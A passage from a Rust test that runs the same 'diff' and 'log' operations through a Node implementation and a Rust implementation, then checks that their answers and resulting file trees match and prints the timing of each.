                op("diff", json!({"path": "<D>/work"})),
                op("log", json!({"path": "<D>/work", "count": 1})),
            ]
        })
        .collect();
    world.reset();
    let start = std::time::Instant::now();
    let mut from_node = node(&world, &ops);
    let node_elapsed = start.elapsed();
    let node_tree = world.tree();
    world.reset();
    let start = std::time::Instant::now();
    let mut from_rust = rust(&world, &ops);
    let rust_elapsed = start.elapsed();
    for answer in from_node.iter_mut().chain(from_rust.iter_mut()) {
        world.normalise(answer);
    }
    assert_eq!(from_rust, from_node);
    assert_eq!(world.tree(), node_tree);
    eprintln!(
        "30 local reads including peer startup: Node {node_elapsed:?}; Rust {rust_elapsed:?}"
    );
}
